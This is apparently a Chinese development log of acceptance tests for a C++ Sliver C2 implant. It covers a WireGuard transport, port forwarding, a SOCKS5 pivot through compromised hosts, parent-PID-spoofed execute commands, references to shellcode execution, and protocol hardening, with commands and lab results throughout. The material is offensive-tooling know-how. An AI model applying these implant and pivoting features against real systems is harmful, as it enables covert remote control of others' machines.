- server：`sliver-server-wgfwd.exe`（`93ca59d7`：WG listener netstack 开启 NIC forwarding）；植入体：子模块 `6e4770e`（含按需 RST）。
- **Windows**：`ELECTRICAL_METEOROLOGY`（100.64.0.72）`wg-portfwd add --bind 4444 --remote 127.0.0.1:8080` → 列表 ID 0；
  Kali `curl -v http://100.64.0.72:4444/` → `Connected` + `HTTP/1.0 200 OK`（Python SimpleHTTP 目录列表 2277 B）；
  `rm 0` 成功；`rm 123` → `no forwarder found for id 123`。
- **Linux**：`SUPER_BATHHOUSE`（100.64.0.74）add → 列表 ID 0；Kali `curl -v http://100.64.0.74:4444/` →
  `Connected` + `HTTP/1.0 200 OK`（Python SimpleHTTP 目录列表 1979 B）；确认 Kali 本机 8080 `python3 -m http.server 8080` 在监听。
- 报错前言：上一轮 Linux 超时的原因是 Kali 本机 8080 未真正监听（Windows 主机上测 127.0.0.1:8080 与 Kali 无关），
  另顺带修了 worker 连目标失败时不发 RST、导致 operator 空挂的问题（`6e4770e`）。

**结论：阶段 D-1 `wg-portfwd add / rm / list` 双端 PASS。** 下一步：D-2 `wg-socks start/stop/list`。

## 64. 阶段 D-2：`wg-socks start / stop / list` 验收单（2026-12-25，子模块 `49a7829`）

### 64.1 实现摘要

- `wg_fwd`：SOCKS 监听器（独立 ID 从 0 递增，同 Go `socksServerID`，8 个槽位）；到 SOCKS 端口的 SYN 建立 `socks=1` 的隧道连接；
  中继线程先做 SOCKS5 服务端握手（no-auth 问候；CONNECT 解析 IPv4 / 域名 / IPv6），用 `sliver_tcp_connect` 拨目标，
  回 0x00/0x05，再进入与 wg-portfwd 相同的双向转发；`stop(id)` 停该 listener 的连接（RST 走现有 tick）；提供 add/remove/count/get。
- 消息 76/77/79：`WGSocksStartReq{Port=1}`、`WGSocksStopReq{ID=1}`、`WGSocks{Server=1,Response=9}`、
  `WGSocksServer{ID=1,LocalAddr=2}`、`WGSocksServers{Servers=1 repeated,Response=9}`；
  stop 找不到 id → `Response.Err = "no server found for id %d"`（对齐 Go）；dispatch 注册三个 handler（resp type = req type）。
- 顺带：portfwd 的 remove 不再误伤 socks 连接（两者 listener_id 初始都为 0）。
- 门禁：WSL ctest 21/21；MinGW 构建 OK；WSL debug 植入体构建 OK。

### 64.2 前置条件（与 D-1 相同）

- server：`sliver-server-wgfwd.exe`（`93ca59d7`）+ `wg -l 51820`（`jobs` 可见）。
- 植入体：用 `49a7829` 重新生成 Windows / Linux（`generate-cpp --wg 192.168.109.1:51820 …`），上线后 `sessions` 里 `Transport=wg`、`[ALIVE]`。
- operator：Kali 上 `wg-op` 已 up（`sudo wg show` 有 latest handshake）。
- 目标机：Windows VM / Kali 各自的 8080 有 HTTP 服务（`python -m http.server 8080` / `python3 -m http.server 8080`），
  本机 `curl http://127.0.0.1:8080/` 有 HTML（SOCKS 代理会从**植入体所在主机**去连这个 127.0.0.1:8080）。

### 64.3 验收步骤（Windows、Linux 各一遍；记下会话隧道 IP）

1. 会话内启动 SOCKS：
   ```text
   use <SESSION_ID>
   wg-socks start --bind 3090
   ```
   期望：`[*] Started SOCKS server on <隧道IP>:3090`（如 `100.64.0.7x:3090`）
2. 列表：
   ```text
   wg-socks
   ```
   期望表头 `ID | Local Address`，一行：`0 | <隧道IP>:3090`
3. **operator（Kali）经 SOCKS 访问目标**（`--socks5` 让 curl 通过植入体去连 127.0.0.1:8080）：
   ```bash
   curl -v --max-time 10 --socks5 <隧道IP>:3090 http://127.0.0.1:8080/
   ```
   期望：`HTTP/1.0 200 OK` + 8080 的目录列表 HTML（与 D-1 相同的 python http.server 页面）。
   可选：再试一次域名目标 `curl -v --max-time 10 --socks5-hostname <隧道IP>:3090 http://<可从植入体访问的域名>/`；
   `curl` 连续 2–3 次/并发验证多连接。
4. 停止：
   ```text
   wg-socks stop 0
   ```
   期望：`[*] Removed socks listener rule <隧道IP>:3090`；再 `wg-socks` 列表为空；Kali 再 curl 失败。
5. 错误路径：
   ```text
   wg-socks stop 123
   ```
   期望：`[!] Error: no server found for id 123`
6. 回归：`ping`→Pong、`sessions` 仍 `[ALIVE]` `Transport=wg`、`wg-portfwd add/list/rm` 仍正常。

### 64.4 失败时收集

- debug 构建（`generate-cpp --debug`）植入体日志：`wg-socks: listener 0 on port 3090`、`wg-socks: SYN on 3090 from …`、
  `wg-socks: target connect failed (host:port)`。
- Kali `curl -v` 全文（看 SOCKS 握手是否完成、CONNECT 目标是否正确）、`sudo wg show`。

### 64.5 状态

**待用户验收**（子模块 `49a7829`）。通过后进入 D-3（`wg-config` 验证：`wg-op.conf` 走 `wg-config` 生成并由 operator 加载，即 D-1/D-2 已用的同一配置）。

### 64.6 阶段 D-2 `wg-socks` 双端验收 PASS（2026-12-25）

- 源码：子模块 `49a7829`；server：`sliver-server-wgfwd.exe`（`93ca59d7`）。
- **Windows** `WIDE_BATHROBE`（100.64.0.76）：`wg-socks start --bind 3090` → `Started SOCKS server on 100.64.0.76:3090`；
  `wg-socks` → `0 | 100.64.0.76:3090`；Kali `curl --socks5 100.64.0.76:3090 http://127.0.0.1:8080/` →
  `SOCKS5 request granted` + `HTTP/1.0 200 OK`（Python 3.15 SimpleHTTP 目录列表 2336 B）；
  `wg-socks stop 0` → `Removed socks listener rule 100.64.0.76:3090`；`wg-socks stop 123` → `no server found for id 123`。
- **Linux** `AGGRESSIVE_BACKPACK`（100.64.0.78）：同样全流程 → `curl --socks5 100.64.0.78:3090 http://127.0.0.1:8080/` →
  `HTTP/1.0 200 OK`（Python 3.13 SimpleHTTP 目录列表 2042 B）；stop/stop-不存在 正常。

**结论：阶段 D-2 `wg-socks start / stop / list` 双端 PASS。**
`wg-config`（D-3）在 D-1/D-2 验收中已实际验证：`wg-config --save wg-op.conf` 生成的 operator 配置改 `Endpoint` 后
经 Kali `wg-quick up` 加载，`wg show` 有 latest handshake/transfer，并用于 `wg-portfwd` 与 `wg-socks` 的隧道路由。
**WireGuard 传输阶段 A/B/C/D 全部收口 PASS。**

## 65. B 区 8 项：协议级验收认领（2026-12-25，W1 文档收口）

> 背景：`114` B 区的 8 个标记此前只有 harness 断言（`tests/mtls-testserver` 运行于 harness；
> 由 `tests/scripts/inject-config-selftest.ps1` 的 marker 列表断言），没有 `104` 验收记录。本次按
> 「协议级验收 + 真机入口说明」认领：8 项都是 RPC 合约 / 并发 / 拒绝路径断言；可通过控制台复现的给出可选命令，
> 其余说明为何只能协议级。

| 标记 | RPC（请求→响应） | C 侧行为 | harness 断言（marker） | 真机控制台入口 | 结论 |
|---|---|---|---|---|---|
| EXECUTE-CHILDREN | 44 ExecuteReq(background) → Pid；136 ExecuteChildrenReq → ExecuteChildren | 记录后台子进程，ExecuteChildren 返回 pid+path；ps 能看到时父 pid 应为植入体 | `P2 EXECUTE-CHILDREN ok: pid=… listed by execute-children and by ps, parent is the implant (pid=…)`（ps 被沙箱过滤时打印 skipped） | `execute -b ping -n 20 127.0.0.1` → `execute-children`（可选） | PASS（协议级） |
| EXECUTE-WINDOWS | 70 ExecuteWindowsReq → 70 ExecuteWindows | Windows 专属路径：Status/Stdout/Pid | `P2 EXECUTE-WINDOWS ok: stdout carries "batch3-execw", Status=0 through the 70 → 70 path` | `execute -P <ppid> -- cmd /c echo batch3-execw`（Windows） | PASS（协议级） |
| CONCURRENCY | 并发：2 个长 ExecuteWindows + 5 个 Ping | 读写线程分离，长命令不阻塞 ping | `P2 CONCURRENCY ok: 5/5 pings answered (slowest …)`（5 s 内各自回显 nonce） | 无单命令；`execute -P …` 与 `ping` 并发即可复现 | PASS（协议级） |
| RECONFIGURE | 83 ReconfigureReq → 84 Reconfigure | 接受并应用（重连间隔 60 s）；随后 ping 正常 | `P2 RECONFIGURE ok: accepted; ping still echoes its nonce` | `reconfig` 仅限 beacon（BeaconCmdsFilter），session 无控制台入口 → 仅协议级 | PASS（协议级） |
| TASK | 2 TaskReq → 2 Task | 空请求必须被明确拒绝（Pid/Data 校验） | `P2 TASK ok: empty request refused with "…Pid and Data are required"` | `msf` / `execute-shellcode` 已 PASS（正向路径）；空请求仅协议级 | PASS（协议级） |
| REGEXT-OS | 90 RegisterExtensionReq(OS=plan9) → 90 | OS 与当前平台不符必须拒绝 | `P2 REGEXT-OS ok: refused with "…declares OS…"` | `extensions load/install` 已 PASS；OS 校验仅协议级 | PASS（协议级） |
| REGEXT-INIT | 90 RegisterExtensionReq(Init=my_init) → 90 | Init 入口不支持 → 拒绝（不得静默接受） | `P2 REGEXT-INIT ok: refused with "…Init entry points are not supported"` | 同上（仅协议级） | PASS（协议级） |
| EXT-REJECT | 91 CallExtensionReq(IsBOF=1 / Export=Run) → 91 | WASI 模块不支持 BOF/Export → 明确拒绝 | `P2 EXT-REJECT ok: IsBOF refused with "…no export/BOF concept"` / `Export refused` | 仅协议级 | PASS（协议级） |

**结论**：B 区 8 项以协议级验收认领（markers 由 `inject-config-selftest.ps1` 的 marker 列表断言）。
可选真机复核 3 条（`execute -b` → `execute-children`；`execute -P …` → 输出/Pid；`reconfig` 仅 beacon 可用）——
若需要逐条真机证据，可按「真机控制台入口」执行后在本文补实测输出；在此之前 B 区标记为 **已认领（协议级 PASS）**，不再悬空。

## 66. W1 文档收口验收单（2026-12-25）

> 范围：W1 = P-G1（B 区 8 项验收认领）+ P-G2（`64-known-debts.md` 编码修复与复核）+ 文档刷新。
> 交付仅文档，**无代码改动**；WSL 门禁复跑 21/21。

### 66.1 交付物

| 交付物 | 位置 | 对应 |
|---|---|---|
| B 区 8 项认领表（RPC / C 侧行为 / marker / 真机入口 / 结论） | `104 §65` | P-G1 |
| `64-known-debts.md` 重写为 UTF-8 并逐条复核，开放项映射到 `119` ID | `docs/refactor/64-known-debts.md` | P-G2 |
| B 区说明互链 + `更新（2026-12-26）` | `114` | 状态表一致 |
| `119` 新增「进度」（W1/P-G1、P-G2 已完成） | `docs/refactor/119-pending-backlog-and-schedule.md §4` | 排期回写 |
| 提交 | `0542a7db`（`docs: W1 - claim the 8 B-region items at protocol level ...`） | — |

### 66.2 验收步骤（复制即用）

1. 提交范围（仓库根）：
   ```powershell
   git show --stat 0542a7db
   ```
   期望：仅 4 个 docs 文件（`104`、`114`、`64`、`119`），无代码文件。

2. `104 §65` 的 8 行认领表齐全：
   ```powershell
   Select-String -Path docs
efactorD-acceptance-sheets.md -Pattern '^\| (EXECUTE-CHILDREN|EXECUTE-WINDOWS|CONCURRENCY|RECONFIGURE|TASK|REGEXT-OS|REGEXT-INIT|EXT-REJECT) ' | Measure-Object | ForEach-Object Count
   ```
   期望：`8`；表内每行带 marker 原文与结论（`PASS（协议级）`）。

3. `64-known-debts.md` 编码已修（无乱码）：
   ```powershell
   Get-Content -Encoding UTF8 docs
efactor4-known-debts.md -TotalCount 8
   Select-String -Path docs
efactor4-known-debts.md -Pattern '119 P-' | Measure-Object | ForEach-Object Count
   ```
   期望：前 8 行中文正常可读（无 `鏃/鎸/…`）；`119 P-` 映射 ≥ 6 条。

4. `114` / `119` 回写：
   ```powershell
   Select-String -Path docs
efactorL-command-acceptance-status.md -Pattern '104 §65','2026-12-26'
   Select-String -Path docs
efactor	9-pending-backlog-and-schedule.md -Pattern '^## 4\. 进度'
   ```
   期望：114 有「B 区 8 项已按协议级验收认领 → 104 §65」与「更新（2026-12-26）」；119 有「4. 进度」。

5. 门禁复跑（无代码改动，仅只读验证）：
   ```powershell
   wsl -d Ubuntu -- /bin/bash /mnt/d/GOPATH/src/C2/sliver/implant-cpp/build/tmp/run_wsl_test.sh
   ```
   期望：`build_exit=0`、`100% tests passed, 0 tests failed out of 21`。

6. **可选**（若要把 B 区 3 项补成真机证据，不阻塞 W1 通过；在 wg 或 mtls 会话均可）：
   - Windows 会话：`execute -b ping -n 20 127.0.0.1` → `execute-children`（列表含该 pid）→ `terminate <pid>`；
   - Windows 会话：`execute -P <ppid> -- cmd /c echo w1-execw` → 输出 `w1-execw`、Status 0、带 Pid；
   - `reconfig` 仅限 beacon，session 上无入口 → `RECONFIGURE` 保持“协议级”说明。

### 66.3 通过判据

- 步骤 1–5 全部符合期望（提交范围仅 docs、8 行齐全、64 无乱码且映射 ≥6、114/119 回写、门禁 21/21）。
- 步骤 6 可选，未执行不影响 W1 通过（B 区已按协议级认领）。

### 66.4 状态

**待用户验收**（提交 `0542a7db`，文档通道）。

## 67. W2：客户端 P3 小项 + `-Beacon` 夹具对齐 验收单（2026-12-25）

### 67.1 改动摘要

| 项 | 改动 | 文件（层） |
|---|---|---|
| P-B1 上传 Ctrl+C | 单发/目录上传的 RPC 由 `context.Background()` 改为 `signal.NotifyContext(..., os.Interrupt)` 绑定（原先该路径 Ctrl+C 无法中断）；chunk 路径沿用既有 ctx；中断文案统一为 `Interrupted at <n> bytes; re-run with --resume to continue`；beacon 等待任务被 Ctrl+C 打断时也报 Interrupted（不再误报 "did not complete in time"） | `client/command/filesystem/upload.go` |
| P-B2 `--dry-run` | `upload` / `download` 新增 `--dry-run`：只打印分片计划（大小/切片数/末片/chunk 规则/目标类型/传输/resume 起点），**不发任何 RPC** | `client/command/filesystem/dryrun.go`（新）、`commands.go`、`upload.go`、`download.go` |
| P-B3 beacon 速度显示 | `transfers` 的 SPEED 改为滚动窗口（最近 ~30 s、≥2 样本）；beacon 慢速片不再恒 `0.0 MiB/s`；完成后显示总体平均 | `client/console/transfers.go`、`client/command/filesystem/transfers.go` |
| P-B4 `-Beacon` 夹具对齐 | `handleBeacon` 按真实服务端：一个 yamux 会话承载多次 check-in；回复由服务端 `sess.Open()` **新 stream** 写回（不是请求流）；不再一次消息后关连接 | `implant-cpp/tests/mtls-testserver/main.go`（子模块） |
| 顺带 | 重编 `sliver-server-wgfwd.exe`（含新客户端命令） | — |

### 67.2 本机门禁

- `gofmt -l`（改动文件）= 空；`go vet ./client/...` = 0；`go build -o slv-cli.exe ./client` = 0；`go build ./server` = 0。
- `go build -o build/mtls-testserver.exe .`（`tests/mtls-testserver`）= 0。
- WSL 门禁 `run_wsl_test.sh`：`100% tests passed, 0 tests failed out of 21`。
- 本机 harness：`tests\scripts\inject-config-selftest.ps1 -Beacon` → `injected-config beacon selftest passed (register + checkin + result)`；
  服务端日志：`BEACON REGISTER ok` → `BEACON CHECKIN ok: tasks=0` → `BEACON TASKS sent: ls(type=5,id=7) portfwd(type=80,id=8)` → `BEACON CHECKIN ok: tasks=2`。

### 67.3 用户验收步骤（真机；本次只改客户端，植入体无需重生成）

前置：用新 `sliver-server-wgfwd.exe`（已含新命令）开控制台；会话/信标已上线。

1. **P-B2 `--dry-run`（无 RPC）**，session 内执行：
   ```text
   upload --dry-run <本地大文件>
   upload --dry-run <本地大文件> -c 1048576
   upload --dry-run <本地大文件> -c 0
   download --dry-run <远端路径>
   ```
   期望：只打印 `[dry-run] …`（`no RPC sent`、`chunk:` 与切片数/末片、或 `plan: single request`、`target/transport`、resume 起点），立即返回；目标端不上传、不下载、无进度行；`-c 0` 显示 `single request`。
2. **P-B1 上传 Ctrl+C**：
   ```text
   upload <本地约 300 MiB 文件> <远端文件>     # 默认 32 MiB 片，前台
   ```
   片间或片内按 Ctrl+C：尽快出现 `Interrupted at <n> bytes; re-run with --resume to continue` 并回到提示符（不是等服务端返回）；随后
   ```text
   upload --resume <同一文件> <远端文件>
   ```
   能从断点续传直至完成。
   单发/目录路径（小文件或目录）：Ctrl+C → 立即 `Interrupted` 返回。
3. **P-B3 beacon 速度**：在 beacon 会话用 `download -B <远端文件> <本地>`（或 `upload -B`）→ 每片完成后再 `transfers`：SPEED 显示非零滚动速率（如 `0.1 MiB/s`），不再恒 `0.0 MiB/s`；结束后显示总平均速度。
4. **P-B4**：本机 harness 已 PASS（67.2）；可再跑一次
   ```powershell
   powershell -NoProfile -ExecutionPolicy Bypass -File tests\scripts\inject-config-selftest.ps1 -Beacon
   ```
   期望末尾 `injected-config beacon selftest passed`。

### 67.4 状态

**待用户验收**（真机项 1–3；P-B4 本机 harness 已通过）。

### 67.5 W2 验收进展（2026-12-25 16:35）

| 项 | 状态 | 证据 / 备注 |
|---|---|---|
| P-B1 上传 Ctrl+C | **PASS（用户验收）** | Windows session：`upload big400.bin up-2-400.bin` 中途 Ctrl+C → `Interrupted at 67108864 bytes` 并回提示符；`upload --resume` 从 100663296 续传至 419430400 完成（49.8 MiB/s）。注：该次控制台进程是 15:07 启动的旧 `sliver-server-wgfwd`，中断文案是旧文本；新构建（16:13）文案为 `Interrupted at N bytes; re-run with --resume to continue` |
| P-B3 beacon 速度 | **PASS（用户验收）** | 用户判定通过（beacon 会话 `download` 21.1 MiB/s 等）；滚动窗口实现仅在 16:13 新构建的控制台 `transfers` 中生效，若旧进程里看到的数字可重启后复看一次 |
| P-B4 `-Beacon` 夹具 | **PASS（用户复跑）** | `inject-config-selftest.ps1 -Beacon` → `injected-config beacon selftest passed (register + checkin + result)`；服务端日志 `BEACON CHECKIN ok: tasks=2`，implant 日志 `yamux: peer SYN stream 2` + `beacon_tasks_decode rc=0 count=2`（新 stream 回复生效） |
| P-B2 `--dry-run` | **未通过（旧控制台进程，非代码缺陷）** | `upload --dry-run D` → `unknown flag: --dry-run`：正在运行的 `sliver-server-wgfwd` 进程启动于 15:07:31，早于 W2 新构建写入 `sliver-server-wgfwd.exe` 的 16:13:24（Go 构建可替换磁盘文件但运行中进程仍用旧镜像）。新 exe 已确认含 `--dry-run` 帮助串与实现串。**待用户重启新 exe 后复测**（见 67.3 第 1 步） |

**结论：W2 部分 PASS** —— B1/B3/B4 通过；B2 待用 16:13 的 `sliver-server-wgfwd.exe` 重启控制台后复测（`upload --help` 应出现 `--dry-run`）。

### 67.6 W2 双端/全项验收 PASS（2026-12-25 16:42）

用户以 16:13 新构建的 `sliver-server-wgfwd.exe` 重启控制台后复测 P-B2（Windows Release session + mtls）：

| 命令 | 实测 |
|---|---|
| `upload --dry-run big400.bin` | `[dry-run] upload: no RPC sent, no bytes transferred`；local 400.0 MiB；remote `big400.bin`；target `session, transport: mtls`；chunk `32.0 MiB (default)`；`plan: 13 slice(s) of up to 33554432 bytes, last slice 16.0 MiB` |
| `upload --dry-run … -c 1048576` | chunk `1.0 MiB (explicit -c)`；`plan: 400 slice(s) …, last slice 1.0 MiB` |
| `upload --dry-run … -c 0` | `plan: single request (400.0 MiB (419430400 bytes), -c 0)` |
| `download --dry-run big400.bin` | `[dry-run] download: no RPC sent…`；chunk `190.0 MiB (default for mtls)`；`plan: chunked; slices = ceil(remote size / chunk); remote size is resolved by one Ls at run time (not sent here)` |

**W2 结论：P-B1 / P-B2 / P-B3 / P-B4 全部 PASS。**
（P-B1：上传 Ctrl+C 中断 + `--resume` 续传完成；P-B3：beacon 速度；P-B4：`-Beacon` 夹具 harness 复跑通过；P-B2：dry-run 计划输出如上，无 RPC/无传输。）

## 68. W3 · WG 硬化（P-C1 cookie/MAC2、P-C2 重放窗口、P-C3 wg_tcp 乱序/评估、P-C4 wg-socks 失败应答）验收单（2026-12-25，子模块 `5a917fc`）

### 68.1 改动摘要

| 项 | 实现 | 文件（子模块） |
|---|---|---|
| P-C1 cookie/MAC2 | XChaCha20-Poly1305（HChaCha20 子密钥）`sliver_xchachapoly_seal/open`；initiation 记录 MAC1，cookie 新鲜（≤120 s）时写 MAC2 = keyed BLAKE2s-128(cookie, msg[:132])；type 3 cookie reply 用 key=BLAKE2s("cookie--"\|\|peer_static_pub)、AAD=上次 MAC1 解密；`handshake()` 与 `poll()` 收到 cookie reply 后重发带 MAC2 的 initiation；rekey 会话跨 `session_init` 保留 cookie | `include/sliver/crypto.h`、`src/crypto/crypto_mbedtls.c`、`include/sliver/wg_noise.h`、`src/transport/wg_noise.c`、`src/transport/wg_device.c` |
| P-C2 重放窗口 | 2048 包滑动窗口（recv_max + 32×64-bit 位图，bit i = recv_max-i）；`transport_open` 先查重放再解密、成功后记录；消费响应/ rekey 换钥时重置 | `wg_noise.c`、`wg_device.c` |
| P-C3 乱序缓存 | 8 段乱序接收缓存（WG_TCP_MSS=1200）：seq>rcv_nxt 时缓存并回 dup ACK，缺口收到后 drain；window scale / SACK / 时间戳评估见 68.5（不做，给理由） | `src/transport/wg_tcp.c`、`include/sliver/wg_tcp.h` |
| P-C4 socks 失败应答 | 目标不可达 / 协议错误：`normal_close=1`（0x05 等应答先入 tx）→ pump flush 后发 FIN；不再 RST 抢先导致应答丢失 | `src/transport/wg_fwd.c` |
| 测试 | `test_wg_noise` 增：MAC2 向量（Go x/crypto/blake2s，`6565f211…`）、cookie reply 向量（Go x/crypto/chacha20poly1305）、篡改拒绝、重放（乱序/重复/超窗/2100 连续递增）；`tests/wgstub` 增 `-cookie` 模式（首个 initiation 回 cookie reply、下一次要求 MAC2）+ `run_wg_device_cookie_test.sh` | `tests/unit/test_wg_noise.c`、`tests/wgstub/main.go`、`tests/wgstub/run_wg_device_cookie_test.sh` |

### 68.2 本机门禁（2026-12-25，全部通过）

| 门禁 | 结果 |
|---|---|
| WSL `run_wsl_test.sh` | `build_exit=0`；**100% tests passed, 0 failed out of 21**（含 wg_noise 新增断言全过） |
| 普通 device 流程 `run_wg_device_test.sh` | `wg device checks passed`（open / 握手 / 回显 / keepalive） |
| cookie 流程 `run_wg_device_cookie_test.sh` | `cookie flow observed (cookie reply -> MAC2 -> handshake response)` + `wg device checks passed`；stub 日志：`STUB cookie reply sent (MAC2 required on the next initiation)` → `STUB initiation: MAC2 valid -> handshake response` |
| MinGW（build/mingw） | 构建 OK |
| MSVC（build/wasm-msvc，VS2022） | 构建 OK |

### 68.3 用户验收（真机 wg 基线回归；需用当前源码重新生成 wg 植入体）

W3 改了 C 植入体，请用 `--wg 192.168.109.1:51820` 重新生成 Windows / Linux 植入体，逐项回归既有 PASS 点：

1. **上线**：`sessions` 显示 `Transport=wg`、`[ALIVE]`；`ping` → Pong、`whoami` 正常。
2. **空闲 ≥5 分钟（跨 100 s rekey）**：会话不掉线（`sessions` 仍 ALIVE；无 `Lost session` / 重连）。
3. **`wg-portfwd`**：`wg-portfwd add --bind 4444 --remote 127.0.0.1:8080` → Kali `curl http://<新tunIP>:4444/` → `HTTP/1.0 200 OK`；`rm 0` 正常。
4. **`wg-socks`**：`wg-socks start --bind 3090` → 列表显示 `0 | <tunIP>:3090`；Kali `curl --socks5 <tunIP>:3090 http://127.0.0.1:8080/` → `SOCKS5 request granted` + 200；`wg-socks stop 0` 正常。

说明：P-C1 的 cookie 路径在真机 server 上需 under-load 才触发（不易造），已由本机 wgstub `-cookie` 流程覆盖；P-C2/P-C3 由单测 + 上述基线回归覆盖；P-C4 为失败路径打磨（非既有 PASS 点）。

### 68.4 状态

**待用户验收（wg 基线回归）**；本机门禁已全部通过（见 68.2）。

### 68.5 P-C3 评估结论（window scale / SACK / 时间戳）

- **window scale：不启用。** 接收缓冲只有 64 KiB（`WG_TCP_RX_CAP=65536`），未缩放 16 位窗口足够通告整个接收缓冲；窗口缩放只在窗口 >64 KiB 时有收益，需先扩大接收缓冲（内存 × 连接数），本轮不做。
- **SACK：不启用。** 乱序缓存只有 8×1200 B = 9.6 KiB，缺口补齐即 drain；对端（gVisor/Linux）丢包由 300 ms RTO 重传恢复。SACK 收益依赖大窗口 × 高 BDP，记为后续可选项。
- **时间戳：不启用。** 隧道 RTT 低，RTO 估计够用；时间戳还要额外协商/回显（PAWS）。记为后续可选项。
- 因此 P-C3 本轮交付 = 乱序接收缓存（8 段）+ 上述评估结论，不新增 TCP 选项，避免影响已验收的 wg 握手/传输路径。

### 68.6 回滚

- 回滚子模块提交 `5a917fc` 即回到 W2 收口状态（`847ae3f`）；回归 `104 §59–§64`（wg 阶段 A–D）。

### 68.7 W3 双端验收 PASS（2026-12-25 17:08）

用户用 `5a917fc` 重新生成 Windows / Linux wg 植入体，真机回归全部通过：

| 项 | Windows（`IMPOSSIBLE_HOBBY`，`100.64.0.81`） | Linux（`RIGHT_MIDWIFE`，`100.64.0.82`） |
|---|---|---|
| 上线 / Transport | `Active C2: wg://192.168.109.1:51820`；`ping` → `Pong 519888` | `Transport=wg`（会话已上线） |
| 空闲/跨 rekey | 16:55:44 首次上线 → 17:04:17 仍正常（约 8.5 分钟，跨 100 s rekey 窗口） | 会话正常 |
| `wg-portfwd` | `add --bind 4444 --remote 127.0.0.1:8080` → `100.64.0.81:4444`；列表 ID 0；`rm 0` 成功；Kali `curl http://100.64.0.81:4444/` → `HTTP/1.0 200 OK`（Python 3.15.3 目录列表，2375 B） | `add` → `100.64.0.82:4444`；列表 ID 0；`rm 0` 成功；Kali `curl http://100.64.0.82:4444/` → `HTTP/1.0 200 OK`（Python 3.13.3 目录列表，2093 B） |
| `wg-socks` | `start --bind 3090` → `100.64.0.81:3090`；列表 ID 0；`stop 0` 成功；Kali `curl --socks5 100.64.0.81:3090 http://127.0.0.1:8080/` → `SOCKS5 request granted` + `HTTP/1.0 200 OK` | `start --bind 3090` → `100.64.0.82:3090`；列表 ID 0；`stop 0` 成功；Kali `curl --socks5 100.64.0.82:3090 http://127.0.0.1:8080/` → `SOCKS5 request granted` + `HTTP/1.0 200 OK` |

**W3 结论：P-C1 / P-C2 / P-C3 / P-C4 全部 PASS**（本机门禁见 68.2：WSL ctest 21/21、普通 device 流程、cookie reply→MAC2 流程、MinGW/MSVC 构建）。

## 69. Backlog · P-D1 wasm memfs 真正层级目录 验收单（2026-12-25，子模块 `2c0d292`）

> Backlog 先行（`119` P-D1，免杀阶段前 C 侧条目）。P-D3（wasm POSIX 覆盖核对）同步关闭，见 69.5。

### 69.1 实现摘要（`src/ext/ext_run.c`）

- 路径规范化：折叠 `//`、`.`；`..` 返回 `ENOTCAPABLE`（76）；空路径 = 当前目录。
- 真层级：`path_create_directory` 要求父目录存在（缺父 → `ENOENT` 44），重名（目录或文件）→ `EEXIST`
  （20）；文件路径同样要求父目录存在。
- `path_open`：相对 preopen 根或已打开的目录 fd 解析；`O_DIRECTORY`（bit1）时把已有目录打开为
  **目录 fd**（新 `EXT_FD_DIR=4`）；对文件加 `O_DIRECTORY` → `ENOTDIR`（54）；缺失且带 `O_CREAT`
  时按完整层级路径建文件（父目录须存在）。
- `fd_readdir`：对 preopen 根或目录 fd，只列出**直接子项**（目录先、文件后），名字为基名；cookie
  语义保持（"已发条数"）；`d_next/ino/namlen/d_type` 布局不变。
- `fd_seek`：目录 fd 仅允许 `SEEK_SET 0`（其余 `ESPIPE`）；`fd_fdstat_get` 对目录 fd 报 directory；
  `fd_close` 可关闭目录 fd；`path_unlink_file` 走同一解析器。
- 兼容性：既有 `wasi-ls` / `wasi-cat` / `wasi-write` 行为不变（根层直接子项仍是 `sub` + `a.txt`）。

### 69.2 本机门禁（2026-12-25，全过）

- WASM_EXT=ON 构建（`/tmp/wasm-ext`）：**ctest 23/23**；`ext_runner: all checks passed`。
  新断言（`test_ext.c`，fixture `tests/fixtures/wasi-memfs.wasm` + `gen_wasi_memfs.py`）：
  - `memfs: 84 byte(s), 3 records, trailing errno=44`
  - `ok memfs: root lists only 'a'; the 'a' fd lists 'b' and 'f1.txt'`
  - `ok memfs: nested paths do not show up in the root listing`
  - `ok memfs: 'a/b' is listed through the directory fd as 'b' (directory)`
  - `ok memfs: 'a/f1.txt' is listed through the directory fd as 'f1.txt' (regular)`
  - `ok memfs: the created file keeps its hierarchy path (a/f1.txt)`
  - `ok memfs: creating a directory with a missing parent returns ENOENT (44)`
- 默认构建（WASM_EXT=OFF）ctest **21/21**；MinGW（build/mingw）与 MSVC（build/wasm-msvc）构建 OK。
- `tests/CMakeLists.txt`：`ext_runner` 追加第 6 个参数（memfs fixture 路径）。

### 69.3 用户验收（真机 wasm / extensions 回归；需用 `2c0d292` 重生成植入体）

> 详细版（逐条命令、期望输出、失败收集、记录表）见 **69.6**。

wasm 扩展走既有 session/beacon RPC（不依赖 wg），任选一条已验收的通道即可：

1. 生成植入体（如 `generate-cpp --mtls 192.168.109.1 --os windows --arch amd64 --format exe --toolchain mingw`）。
2. 按 `104 §56.6.2` 的 wasm 验收路径回归：
   - `extensions install`（或 `wasm` 命令）加载 hello 模块 → 输出 `hello`；
   - `wasm ls`（`wasi-ls` 类模块）目录列表仍正常（`sub` 目录 + `a.txt` 文件）；
   - `extensions` 四子命令（load/install/rm）+ 重新 `load` 正常。
3. 期望：全部与 `104 §56.6.2` 相同，无回退（嵌套目录语义由本机 fixture 覆盖，真机只需确认未回退）。

### 69.4 状态

**待用户真机回归**（详细验收单见 69.6）；本机门禁（69.2）已通过。

### 69.5 顺带关闭：P-D3 wasm POSIX 覆盖核对

- 证据：`server/cppbuild/cppbuild.go` 对所有目标无条件传 `-DSLIVER_ENABLE_WASM_EXT=ON`；`CMakeLists.txt`
  在 gate ON 时对 MSVC 与非 MSVC 都编译 `wasm3_vendor` + `src/ext/ext_run.c`；Linux zig 构建的 wasm
  验收已 PASS（`104 §56.6.2`）。
- 结论：POSIX 构建开关/覆盖已确认，**P-D3 关闭，无需改代码**。

### 69.6 P-D1 详细验收单（真机 wasm / extensions 回归；逐条步骤 + 期望 + 失败收集）

> 范围：子模块 `2c0d292`（wasm memfs 层级目录）。wasm 扩展走既有 session/beacon RPC，**任选已验收通道**
> （mtls / http / wg 均可；下面以 mtls 为例）。C 侧改了 `ext_run.c`，**必须用不少于 `2c0d292` 的源码重新生成植入体**。

#### 69.6.1 前置（一次性）

| 项 | 要求 |
|---|---|
| 源码 | 子模块 `implant-cpp` ≥ `2c0d292`（`git -C implant-cpp log --oneline -1` 核对） |
| Server console | 现有 server 即可（本次未改服务端 RPC）；确认是会用到的那个 exe（如 `sliver-server-wgfwd.exe`） |
| Listener | `listeners` 中已有 mtls `192.168.109.1:8888`（或其它已验收通道） |
